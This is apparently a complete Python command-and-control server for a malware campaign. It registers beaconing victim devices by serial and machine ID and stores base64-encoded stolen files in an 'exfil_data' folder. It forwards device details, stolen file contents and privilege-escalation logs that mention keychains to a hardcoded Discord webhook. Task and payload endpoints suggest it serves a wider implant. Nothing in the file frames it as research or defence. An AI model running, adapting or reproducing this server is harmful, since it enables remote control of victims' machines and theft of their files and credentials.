import http.server,json,urllib.request,base64,os,time,threading
from datetime import datetime
WEBHOOK='https://discord.com/api/webhooks/1578891243432312932/Nm_VLHnxIONvBI6bsQDnk9Vm_2f6Ba-Q1nBcnwpnwMrSJHjpysGjp3ncp6-Ut5ZtJkeJ'
PORT=9090
devices={}
os.makedirs('exfil_data',exist_ok=True)
def discord(msg,title=None,color=0x8B0000):
 def _s():
  try:
   p={'embeds':[{'title':(title or '')[:256],'description':msg[:4000],'color':color,'timestamp':datetime.utcnow().isoformat()+'Z'}]} if title else {'content':msg[:1990]}
   r=urllib.request.Request(WEBHOOK,data=json.dumps(p).encode(),headers={'Content-Type':'application/json'})
   urllib.request.urlopen(r,timeout=10)
  except Exception as e: print(f'[DC] {e}')
 threading.Thread(target=_s,daemon=True).start()
class H(http.server.BaseHTTPRequestHandler):
 def log_message(self,f,*a):pass
 def cors(self):
  self.send_header('Access-Control-Allow-Origin','*')
  self.send_header('Access-Control-Allow-Methods','GET,POST,OPTIONS')
  self.send_header('Access-Control-Allow-Headers','Content-Type')
 def jr(self,c,o):
  b=json.dumps(o).encode();self.send_response(c);self.cors();self.send_header('Content-Type','application/json');self.send_header('Content-Length',str(len(b)));self.end_headers();self.wfile.write(b)
 def do_OPTIONS(self):
  self.send_response(204);self.cors();self.end_headers()
 def do_GET(self):
  p=self.path.split('?')[0]
  if p=='/api/health':self.jr(200,{'ok':True})
  elif p=='/stats':self.jr(200,{'devices':len(devices),'list':list(devices.keys())})
  else:self.jr(404,{'error':'nf'})
 def do_POST(self):
  p=self.path.split('?')[0];l=int(self.headers.get('Content-Length',0));b=self.rfile.read(l) if l else b''
  ct=self.headers.get('Content-Type','')
  try:d=json.loads(b) if 'json' in ct else {k:v[0] for k,v in __import__('urllib.parse',fromlist=['parse_qs']).parse_qs(b.decode()).items()}
  except:d={'raw':b.decode(errors='replace')}
  if p=='/beacon':
   uid=d.get('uuid','?');info=d.get('device_info',{})
   devices[uid]={'info':info,'ts':int(time.time())}
   if not devices[uid].get('n'):devices[uid]['n']=1;discord(f"Serial: {info.get('serial','?')}\nUniqueID: {info.get('unique','?')}\nMachine: {info.get('machine','?')}",'NEW DEVICE ONLINE',0x00FF00)
   self.jr(200,{'type':'noop'})
  elif p=='/result':
   uid=d.get('uuid','?');fn=d.get('filename','r.json');cat=d.get('category','?');db=d.get('data','')
   if db:
    raw=base64.b64decode(db);fp=f'exfil_data/{uid}/{fn}';os.makedirs(os.path.dirname(fp),exist_ok=True);open(fp,'wb').write(raw)
    discord(f'File: {fn}\nDevice: {uid}\nCategory: {cat}\nSize: {len(raw)} bytes',f'Exfil: {fn}',0xFF4444)
    if len(raw)<1500:
     try:discord('```\n'+raw.decode()+'\n```',f'Content: {fn}',0x44FF44)
     except:pass
   self.jr(200,{'ok':True})
  elif p=='/pelog':
   m=d.get('msg','')
   if any(k in m.lower() for k in ['success','stage1','fail','error','keychain']):discord(m,'PE LOG',0x4444FF)
   self.jr(200,{'ok':True})
  elif p=='/opslog':self.jr(200,{'ok':True})
  elif p=='/api/task/pull':self.jr(200,{'ok':True,'data':{'pull_id':'p1','tasks':[],'defaults':{'actions':[]},'result_urls':[],'settings':{}}})
  elif p=='/api/payload/get':self.jr(200,{'detail':'not_found'})
  elif p=='/api/pe/report':self.jr(200,{'ok':True,'data':{'ok':True,'commands':[]}})
  elif p=='/api/promo/active':self.jr(200,{'ok':True,'urls':[],'default':'-1'})
  elif p=='/api/promo/result':self.jr(200,{'ok':True})
  elif p=='/api/task/pipeline/done':self.jr(200,{'ok':True})
  elif p=='/api/task/upload_error':self.jr(200,{'ok':True})
  elif p=='/api/payload/outcome' or p=='/api/payload/fallback':
   o=d.get('outcome',d.get('error','?'));discord(f'Module: {d.get("module_id","?")}\nStatus: {o}\nDevice: {d.get("uid","?")}',f'{d.get("module_id","?")}: {o}',0xFFAA00)
   self.jr(200,{'ok':True})
  else:self.jr(200,{'ok':True})
print('C2 server starting on port',PORT)
discord('C2 Server Started','SERVER ONLINE',0x00FF00)
http.server.HTTPServer(('0.0.0.0',PORT),H).serve_forever()
